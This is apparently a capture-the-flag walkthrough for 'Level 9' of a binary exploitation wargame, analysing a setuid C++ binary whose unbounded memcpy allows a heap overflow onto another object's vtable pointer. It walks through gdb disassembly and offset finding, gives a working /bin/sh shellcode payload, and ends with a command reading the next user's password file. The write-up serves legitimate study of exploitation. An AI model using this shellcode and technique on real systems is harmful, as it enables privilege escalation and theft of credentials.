# Level 9


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.cpp) <<

<br>


## TL;DR:

```bash
./level9 $(printf '\x10\xa0\x04\x08\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x0c\xa0\x04\x08') << EOF
cat /home/user/bonus0/.pass
EOF
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 level9 level9   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 level9 level9  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 level9 level9 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 bonus0 users  6720 Mar  6  2016 level9
> -rw-r--r--+ 1 level9 level9   65 Sep 23  2015 .pass
> -rw-r--r--  1 level9 level9  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `level9` binary:
```bash
gdb -q ./level9
info function
```

> ```asm
> All defined functions:
> 
> Non-debugging symbols:
> 0x08048464  _init
> 0x080484b0  __cxa_atexit
> 0x080484b0  __cxa_atexit@plt
> 0x080484c0  __gmon_start__
> 0x080484c0  __gmon_start__@plt
> 0x080484d0  std::ios_base::Init::Init()
> 0x080484d0  _ZNSt8ios_base4InitC1Ev@plt
> 0x080484e0  __libc_start_main
> 0x080484e0  __libc_start_main@plt
> 0x080484f0  _exit
> 0x080484f0  _exit@plt
> 0x08048500  _ZNSt8ios_base4InitD1Ev
> 0x08048500  _ZNSt8ios_base4InitD1Ev@plt
> 0x08048510  memcpy
> 0x08048510  memcpy@plt
> 0x08048520  strlen
> 0x08048520  strlen@plt
> 0x08048530  operator new(unsigned int)
> 0x08048530  _Znwj@plt
> 0x08048540  _start
> 0x08048570  __do_global_dtors_aux
> 0x080485d0  frame_dummy
> 0x080485f4  main
> 0x0804869a  __static_initialization_and_destruction_0(int, int)
> 0x080486da  _GLOBAL__sub_I_main
> 0x080486f6  N::N(int)
> 0x080486f6  N::N(int)
> 0x0804870e  N::setAnnotation(char*)
> 0x0804873a  N::operator+(N&)
> 0x0804874e  N::operator-(N&)
> 0x08048770  __libc_csu_init
> 0x080487e0  __libc_csu_fini
> 0x080487e2  __i686.get_pc_thunk.bx
> 0x080487f0  __do_global_ctors_aux
> 0x0804881c  _fini
> ```
> It looks like it's a C++ program, and the interesting functions are `main`, `N::N(int)`, `N::setAnnotation(char*)`, `N::operator+(N&)`, and `N::operator-(N&)`.


#### Step 3:

- Let's disassemble those functions:

```bash
set pagination off
disas main
disas 'N::N(int)'
disas 'N::setAnnotation(char*)'
disas 'N::operator+(N&)'
disas 'N::operator-(N&)'
```

> ```asm
> Dump of assembler code for function main:
>     0x080485f4 <+0>:    push   %ebp
>     0x080485f5 <+1>:    mov    %esp,%ebp
>     0x080485f7 <+3>:    push   %ebx
>     0x080485f8 <+4>:    and    $0xfffffff0,%esp          ; align stack to 16 bytes
>     0x080485fb <+7>:    sub    $0x20,%esp                ; allocate 32 bytes on stack
>     0x080485fe <+10>:   cmpl   $0x1,0x8(%ebp)            ; compare argc with 1
>     0x08048602 <+14>:   jg     0x8048610 <main+28>       ; if argc > 1, continue
>     0x08048604 <+16>:   movl   $0x1,(%esp)               ; arg1 = 1
>     0x0804860b <+23>:   call   0x80484f0 <_exit@plt>     ; _exit(1) when argc <= 1
>     0x08048610 <+28>:   movl   $0x6c,(%esp)              ; arg1 = 0x6c (108 bytes)
>     0x08048617 <+35>:   call   0x8048530 <_Znwj@plt>     ; operator new(108) -> first N object
>     0x0804861c <+40>:   mov    %eax,%ebx                 ; %ebx = new N
>     0x0804861e <+42>:   movl   $0x5,0x4(%esp)            ; arg2 = 5
>     0x08048626 <+50>:   mov    %ebx,(%esp)               ; arg1 = this (first N*)
>     0x08048629 <+53>:   call   0x80486f6 <_ZN1NC2Ei>     ; N::N(this, 5)
>     0x0804862e <+58>:   mov    %ebx,0x1c(%esp)           ; [esp+0x1c] = obj1 (value = 5)
>     0x08048632 <+62>:   movl   $0x6c,(%esp)              ; arg1 = 0x6c (108 bytes)
>     0x08048639 <+69>:   call   0x8048530 <_Znwj@plt>     ; operator new(108) -> second N object
>     0x0804863e <+74>:   mov    %eax,%ebx                 ; %ebx = new N
>     0x08048640 <+76>:   movl   $0x6,0x4(%esp)            ; arg2 = 6
>     0x08048648 <+84>:   mov    %ebx,(%esp)               ; arg1 = this (second N*)
>     0x0804864b <+87>:   call   0x80486f6 <_ZN1NC2Ei>     ; N::N(this, 6)
>     0x08048650 <+92>:   mov    %ebx,0x18(%esp)           ; [esp+0x18] = obj2 (value = 6)
>     0x08048654 <+96>:   mov    0x1c(%esp),%eax           ; %eax = obj1
>     0x08048658 <+100>:  mov    %eax,0x14(%esp)           ; [esp+0x14] = obj1
>     0x0804865c <+104>:  mov    0x18(%esp),%eax           ; %eax = obj2
>     0x08048660 <+108>:  mov    %eax,0x10(%esp)           ; [esp+0x10] = obj2
>     0x08048664 <+112>:  mov    0xc(%ebp),%eax            ; %eax = argv
>     0x08048667 <+115>:  add    $0x4,%eax                 ; %eax = &argv[1]
>     0x0804866a <+118>:  mov    (%eax),%eax               ; %eax = argv[1]
>     0x0804866c <+120>:  mov    %eax,0x4(%esp)            ; arg2 = argv[1]
>     0x08048670 <+124>:  mov    0x14(%esp),%eax           ; %eax = obj1
>     0x08048674 <+128>:  mov    %eax,(%esp)               ; arg1 = this (obj1)
>     0x08048677 <+131>:  call   0x804870e <_ZN1N13setAnnotationEPc> ; obj1->setAnnotation(argv[1])
>     0x0804867c <+136>:  mov    0x10(%esp),%eax           ; %eax = obj2
>     0x08048680 <+140>:  mov    (%eax),%eax               ; %eax = obj2->vptr (0x8048848)
>     0x08048682 <+142>:  mov    (%eax),%edx               ; %edx = vtable[0] == N::operator+(N&)
>     0x08048684 <+144>:  mov    0x14(%esp),%eax           ; %eax = obj1
>     0x08048688 <+148>:  mov    %eax,0x4(%esp)            ; arg2 = *obj1 (reference parameter N&)
>     0x0804868c <+152>:  mov    0x10(%esp),%eax           ; %eax = obj2
>     0x08048690 <+156>:  mov    %eax,(%esp)               ; arg1 = this (obj2)
>     0x08048693 <+159>:  call   *%edx                     ; (*obj2)(*obj1) -> obj2->operator+(*obj1)
>     0x08048695 <+161>:  mov    -0x4(%ebp),%ebx
>     0x08048698 <+164>:  leave  
>     0x08048699 <+165>:  ret    
> End of assembler dump.
> ```
> Creates `new N(5)` and `new N(6)`, then calls `obj1->setAnnotation(argv[1])`, and finally calls `obj2->operator+(*obj1)`.

> ```asm
> Dump of assembler code for function _ZN1NC2Ei:  ('N::N(int)')
>     0x080486f6 <+0>:   push   %ebp
>     0x080486f7 <+1>:   mov    %esp,%ebp
>     0x080486f9 <+3>:   mov    0x8(%ebp),%eax            ; %eax = this
>     0x080486fc <+6>:   movl   $0x8048848,(%eax)         ; this->vptr = &vtable_N[0] (0x8048848)
>     0x08048702 <+12>:  mov    0x8(%ebp),%eax            ; %eax = this
>     0x08048705 <+15>:  mov    0xc(%ebp),%edx            ; %edx = int arg
>     0x08048708 <+18>:  mov    %edx,0x68(%eax)           ; this->val = arg (this + 104)
>     0x0804870b <+21>:  pop    %ebp
>     0x0804870c <+22>:  ret    
> End of assembler dump.
> ```
> Sets `this->val = arg`.

> ```asm 
> Dump of assembler code for function _ZN1N13setAnnotationEPc:  ('N::setAnnotation(char*)')
>     0x0804870e <+0>:   push   %ebp
>     0x0804870f <+1>:   mov    %esp,%ebp
>     0x08048711 <+3>:   sub    $0x18,%esp
>     0x08048714 <+6>:   mov    0xc(%ebp),%eax            ; %eax = char *s
>     0x08048717 <+9>:   mov    %eax,(%esp)               ; arg1 = s
>     0x0804871a <+12>:  call   0x8048520 <strlen@plt>    ; len = strlen(s)
>     0x0804871f <+17>:  mov    0x8(%ebp),%edx            ; %edx = this
>     0x08048722 <+20>:  add    $0x4,%edx                 ; %edx = this->annotation (this + 4)
>     0x08048725 <+23>:  mov    %eax,0x8(%esp)            ; arg3 = len (unbounded!)
>     0x08048729 <+27>:  mov    0xc(%ebp),%eax            ; %eax = s
>     0x0804872c <+30>:  mov    %eax,0x4(%esp)            ; arg2 = s
>     0x08048730 <+34>:  mov    %edx,(%esp)               ; arg1 = this->annotation
>     0x08048733 <+37>:  call   0x8048510 <memcpy@plt>    ; memcpy(this->annotation, s, strlen(s)) -> heap overflow
>     0x08048738 <+42>:  leave  
>     0x08048739 <+43>:  ret                              ; returns this->annotation
> End of assembler dump.
> ```
> Does `memcpy(this->annotation, s, strlen(s))`.

> ```asm 
> Dump of assembler code for function _ZN1NplERS_:  ('N::operator+(N&)')
>     0x0804873a <+0>:   push   %ebp
>     0x0804873b <+1>:   mov    %esp,%ebp
>     0x0804873d <+3>:   mov    0x8(%ebp),%eax            ; %eax = this
>     0x08048740 <+6>:   mov    0x68(%eax),%edx           ; %edx = this->val
>     0x08048743 <+9>:   mov    0xc(%ebp),%eax            ; %eax = &other
>     0x08048746 <+12>:  mov    0x68(%eax),%eax           ; %eax = other.val
>     0x08048749 <+15>:  add    %edx,%eax                 ; return this->val + other.val
>     0x0804874b <+17>:  pop    %ebp
>     0x0804874c <+18>:  ret    
> End of assembler dump.
> ```
> Returns `return this->val + other.val`.

> ```asm 
> Dump of assembler code for function _ZN1NmiERS_:  ('N::operator-(N&)')
>     0x0804874e <+0>:   push   %ebp
>     0x0804874f <+1>:   mov    %esp,%ebp
>     0x08048751 <+3>:   mov    0x8(%ebp),%eax            ; %eax = this
>     0x08048754 <+6>:   mov    0x68(%eax),%edx           ; %edx = this->val
>     0x08048757 <+9>:   mov    0xc(%ebp),%eax            ; %eax = &other
>     0x0804875a <+12>:  mov    0x68(%eax),%eax           ; %eax = other.val
>     0x0804875d <+15>:  mov    %edx,%ecx
>     0x0804875f <+17>:  sub    %eax,%ecx                 ; this->val - other.val
>     0x08048761 <+19>:  mov    %ecx,%eax
>     0x08048763 <+21>:  pop    %ebp
>     0x08048764 <+22>:  ret    
> End of assembler dump.
> ```
> Returns `return this->val - other.val`.

- Here we just have an unprotected `memcpy` that allows us to overflow the `annotation` in the heap.

- Overflow in the heap ==> Overwrite the frame base pointer (EBP) ==> Execute arbitrary code.


#### Step 4:

- Let's first see how long we have until we overwrite the EBP:
```bash
gdb -q ./level9
run Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag
```

> ```
> Program received signal SIGSEGV, Segmentation fault.
> 0x08048682 in main ()
> ```
> `0x08048682` does not correspond to any part of the pattern.

It corresponds to:
```asm
          0x08048677 <+131>:  call   0x804870e <_ZN1N13setAnnotationEPc> ; obj1->setAnnotation(argv[1])
          0x0804867c <+136>:  mov    0x10(%esp),%eax           ; %eax = obj2
          0x08048680 <+140>:  mov    (%eax),%eax               ; %eax = obj2->vptr (0x8048848)
HERE ==>  0x08048682 <+142>:  mov    (%eax),%edx               ; %edx = vtable[0] == N::operator+(N&)
```
So it's when dereferencing the vtable of `obj2` to call `operator+`. This means we have overwritten the vtable pointer of `obj2` with our payload.

Let's verify that and get the offset:
```bash
info registers eax
```

> ```
> eax            0x41366441        1094083649
> ```
> `0x41366441` corresponds to an offset of `108` bytes.

So in the memory, we have:
```
|                                 obj2->vtable[0]             |
|    obj1->annotation     pointer to N::operator+(N&)         |
|           |                           |               |     |
|    ...    |         108 bytes         |    4 bytes    | ... |
|           |                           |               |     |
|       0x804a00c                                             |
```

> To get the address of `obj2->annotation`, we can use `gdb` to find it:
> ```bash
> gdb -q ./level9
> b *main+136
> run whatever
> x $eax
> ```
> `<main+136>` is just after `obj1->setAnnotation(argv[1])` so we have in `%eax` the address of `obj1->annotation`.
>
> We get `&obj1->annotation = 0x804a00c`. This is where we will put our payload.


#### Step 5:

The payload (what we will put in `obj2->annotation`) should:

1. Contains a shellcode to execute `/bin/sh`:
  ```
  Payload: <shellcode>
  ```

2. Overwrite the vtable pointer of `obj2` with the address of our shellcode:
  ```
  Payload: <shellcode> <padding_until_vtable> <shellcode_address>
  ```

3. But because it will be dereferenced as a function pointer, we need to make another jump:
  ```
  Payload: <shellcode_address> <shellcode> <padding_until_vtable> <address_of_'shellcode_address'>
  ```

Compiled, we have:
| **Name**                           | **Description**                       | **Size**     | **Value**                                                                                                                                          |
| ---------------------------------- | ------------------------------------- | ------------ | -------------------------------------------------------------------------------------------------------------------------------------------------- |
| `<address_of_'shellcode_address'>` | *`obj1->annotation == 0x804a00c`*     | **4 bytes**  | `\x0c` `\xa0` `\x04` `\x08`                                                                                                                        |
| `<shellcode_address>`              | *`obj1->annotation + 4 == 0x804a010`* | **4 bytes**  | `\x10` `\xa0` `\x04` `\x08`                                                                                                                        |
| `<shellcode>`                      | *`/bin/sh`*                           | **21 bytes** | `\x31` `\xc9` `\xf7` `\xe1` `\x51` `\x68` `\x2f` `\x2f` `\x73` `\x68` `\x68` `\x2f` `\x62` `\x69` `\x6e` `\x89` `\xe3` `\xb0` `\x0b` `\xcd` `\x80` |
| `<padding_until_vtable>`           | *108 - 21 - 4 = 83*                   | **83 bytes** | `A` * 83                                                                                                                                           |

All together, we got:
```
\x10\xa0\x04\x08\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x0c\xa0\x04\x08
```


#### Step 6:

- Let's get the flag:
```bash
./level9 $(printf '\x10\xa0\x04\x08\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x0c\xa0\x04\x08')
```

- Once inside the program:
```bash
cat /home/user/bonus0/.pass
```


<br>

[[<<]](/level8/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/bonus0/walkthrough.md)
